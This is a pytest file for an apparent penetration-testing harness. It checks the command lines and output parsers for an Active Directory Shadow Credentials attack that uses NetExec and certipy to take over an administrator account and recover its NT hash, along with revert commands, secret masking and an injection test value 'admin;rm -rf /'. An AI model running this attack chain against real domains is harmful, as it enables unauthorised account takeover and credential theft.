"""Shadow Credentials tool layer: argv shape (add + DeviceID-keyed revert), the login mask, the
injection guard, and parsers matched against the REAL NetExec / certipy lines verified in the
runner container. No network: this proves the argument vectors and parsers, not a live DC."""

from __future__ import annotations

import pytest

from turboharness.tools import shadowcred as sc
from turboharness.policy.scope import ActionClass

# a credential cache as the engine reveals one: its first bytes are 05 04
CCACHE = __import__("base64").b64encode(b"\x05\x04not-a-real-cache").decode("ascii")


GUID = "0f8fad5b-d9cb-469f-a165-70867728950e"  # a sample KeyCredential DeviceID (format-D)


def _req(**over):
    base = dict(domain="corp.example", username="jdoe", dc_ip="10.0.0.10",
                target="administrator", password="LowPriv-P@ss!")
    base.update(over)
    return sc.ShadowCredRequest(**base)


# -- add argv ------------------------------------------------------------------------------------

def test_add_argv_shape_and_module_options():
    argv = sc.build_add_argv(_req())
    assert argv[:3] == ["nxc", "ldap", "10.0.0.10"]
    # -u next to -d is the sAMAccountName. nxc hands both to the bind unchanged, so the UPN this
    # used to build here (jdoe@corp.example, with -d corp.example) was a login that never succeeded.
    assert argv[argv.index("-u") + 1] == "jdoe" and argv[argv.index("-d") + 1] == "corp.example"
    assert sc.build_add_argv(_req(username="jdoe@corp.example"))[3:5] == ["-u", "jdoe"]
    assert "-M" in argv and argv[argv.index("-M") + 1] == "shadow-creds"
    assert "-o" in argv
    assert "TARGET=administrator" in argv
    assert "ACTION=add" in argv
    # the login secret is on the wire in the clear only when not masked
    assert argv[argv.index("-p") + 1] == "LowPriv-P@ss!"


def test_add_argv_masks_the_login_secret():
    argv = sc.build_add_argv(_req(), mask=True)
    assert "LowPriv-P@ss!" not in argv
    assert argv[argv.index("-p") + 1] == "********"


def test_render_command_never_leaks_the_secret():
    cmd = sc.render_command(_req())
    assert "LowPriv-P@ss!" not in cmd
    assert "ACTION=add" in cmd and "********" in cmd


def test_add_argv_hash_login_uses_H_with_lm_nt_pair():
    argv = sc.build_add_argv(_req(password=None, nt_hash="a" * 32))
    assert argv[argv.index("-H") + 1] == f"{sc._BLANK_LM}:{'a' * 32}"


def test_add_argv_aes_and_ccache_logins():
    aes = sc.build_add_argv(_req(password=None, aes_key="b" * 64))
    assert aes[aes.index("--aesKey") + 1] == "b" * 64
    cc = sc.build_add_argv(_req(password=None, use_ccache=True, ccache_b64=CCACHE))
    assert "-k" in cc and "--use-kcache" in cc


def test_machine_account_target_passes_guard():
    # a computer victim carries a '$' that is not in _SAFE_ARG; the TARGET token is exempt
    argv = sc.build_add_argv(_req(target="DC01$"))
    assert "TARGET=DC01$" in argv


def test_machine_account_login_passes_guard():
    argv = sc.build_add_argv(_req(username="attacker$"))
    assert argv[argv.index("-u") + 1] == "attacker$"


# -- revert (remove) argv, keyed on the added DeviceID -------------------------------------------

def test_remove_argv_is_keyed_on_the_added_device_id():
    argv = sc.build_remove_argv(_req(), device_id=GUID)
    assert "ACTION=remove" in argv
    assert f"DEVICE_ID={GUID}" in argv
    assert "TARGET=administrator" in argv  # same victim as the add
    assert argv[:3] == ["nxc", "ldap", "10.0.0.10"]


def test_remove_argv_rejects_a_non_guid_device_id():
    with pytest.raises(ValueError):
        sc.build_remove_argv(_req(), device_id="not-a-guid")
    with pytest.raises(ValueError):
        sc.build_remove_argv(_req(), device_id="12345")


def test_remove_argv_masks_the_login_secret():
    argv = sc.build_remove_argv(_req(), device_id=GUID, mask=True)
    assert "LowPriv-P@ss!" not in argv
    assert argv[argv.index("-p") + 1] == "********"


def test_manual_revert_command_is_masked_and_carries_the_device_id():
    cmd = sc.manual_revert_command(_req(), device_id=GUID)
    assert "LowPriv-P@ss!" not in cmd
    assert f"DEVICE_ID={GUID}" in cmd and "ACTION=remove" in cmd


# -- certipy auth chain argv ---------------------------------------------------------------------

def test_auth_argv_targets_the_victim_with_the_pfx():
    argv = sc.build_auth_argv(_req(), pfx_path="/w/administrator_%s.pfx" % GUID)
    assert argv[:2] == ["certipy", "auth"]
    assert argv[argv.index("-pfx") + 1] == "/w/administrator_%s.pfx" % GUID
    assert argv[argv.index("-dc-ip") + 1] == "10.0.0.10"
    assert argv[argv.index("-username") + 1] == "administrator"
    assert argv[argv.index("-domain") + 1] == "corp.example"
    assert "-p" not in argv  # the cert IS the credential; no login secret in the auth step


def test_auth_argv_computer_username_with_dollar_passes_guard():
    argv = sc.build_auth_argv(_req(target="DC01$"), pfx_path="/w/DC01.pfx")
    assert argv[argv.index("-username") + 1] == "DC01$"


# -- parsers matched to the VERIFIED real lines --------------------------------------------------

def test_parse_add_matches_the_real_netexec_lines():
    # exact message strings from nxc modules/shadow-creds.py add(), with the LDAP column prefix
    stdout = (
        f"LDAP        10.0.0.10  389    DC01  [+] Added KeyCredential with device ID {GUID} to administrator\n"
        f"LDAP        10.0.0.10  389    DC01  PFX: /root/.nxc/modules/shadow-creds/administrator_{GUID}.pfx\n"
    )
    out = sc.parse_add(stdout)
    assert out["ok"] is True
    assert out["device_id"] == GUID
    assert out["target"] == "administrator"
    assert out["pfx_path"] == f"/root/.nxc/modules/shadow-creds/administrator_{GUID}.pfx"


def test_parse_add_failed_write_is_not_ok_even_if_a_pfx_was_retained():
    # on a failed directory modify the module logs a fail + "Generated PFX retained at", NOT the
    # "Added KeyCredential" success line -> parse_add must report ok False.
    stdout = (
        "LDAP        10.0.0.10  389    DC01  [-] Failed to add the KeyCredential: insufficientAccessRights\n"
        f"LDAP        10.0.0.10  389    DC01  Generated PFX retained at /tmp/x_{GUID}.pfx\n"
    )
    out = sc.parse_add(stdout)
    assert out["ok"] is False and out["device_id"] is None


def test_parse_remove_matches_the_real_netexec_line():
    stdout = f"LDAP        10.0.0.10  389    DC01  [+] Removed KeyCredential {GUID} from administrator\n"
    out = sc.parse_remove(stdout)
    assert out["ok"] is True
    assert out["device_id"] == GUID
    assert out["target"] == "administrator"


def test_parse_auth_recovers_nt_hash_and_ccache_from_the_real_certipy_lines():
    # exact certipy 5.1.0 auth.py lines (auth.py:889 and auth.py:721)
    stdout = (
        "[*] Using principal: administrator@corp.example\n"
        "[*] Trying to get TGT...\n"
        "[*] Got TGT\n"
        "[*] Wrote credential cache to 'administrator.ccache'\n"
        "[*] Got hash for 'administrator@corp.example': "
        "aad3b435b51404eeaad3b435b51404ee:cafebabedeadbeefcafebabedeadbeef\n"
    )
    out = sc.parse_auth(stdout)
    assert out["nt_hash"] == "cafebabedeadbeefcafebabedeadbeef"
    assert out["upn"] == "administrator@corp.example"
    assert out["ccache_path"] == "administrator.ccache"


# -- one-secret rule, spec round-trip, change record ---------------------------------------------

def test_exactly_one_secret_is_required():
    with pytest.raises(ValueError):
        _req(password="x", nt_hash="a" * 32)          # two secrets
    with pytest.raises(ValueError):
        sc.ShadowCredRequest(domain="corp.example", username="jdoe", dc_ip="10.0.0.10",
                             target="administrator")   # zero secrets


def test_target_injection_is_rejected_at_validation():
    with pytest.raises(ValueError):
        _req(target="admin;rm -rf /")
    with pytest.raises(ValueError):
        _req(target="a b")  # spaces are not a sAMAccountName


def test_spec_round_trip_rebuilds_the_request_with_the_revealed_secret():
    spec = sc.ShadowCredSpec(domain="corp.example", username="jdoe", credential_id="loot-1",
                             dc_ip="10.0.0.10", target="administrator")
    req = spec.to_request(password="revealed-at-runtime")
    assert req.target == "administrator" and req.password == "revealed-at-runtime"
    assert req.action_class() is ActionClass.intrusive


def test_change_record_is_metadata_only_and_keyed_on_device_id():
    rec = sc.change_record(_req(), device_id=GUID, reverted=True)
    assert rec["kind"] == "msDS-KeyCredentialLink"
    assert rec["object"] == "administrator"
    assert rec["value"] == GUID
    assert rec["reverted"] is True
    # the revert hint is the masked remove command: carries the DeviceID, never the secret
    assert f"DEVICE_ID={GUID}" in rec["revert_hint"]
    assert "LowPriv-P@ss!" not in rec["revert_hint"]
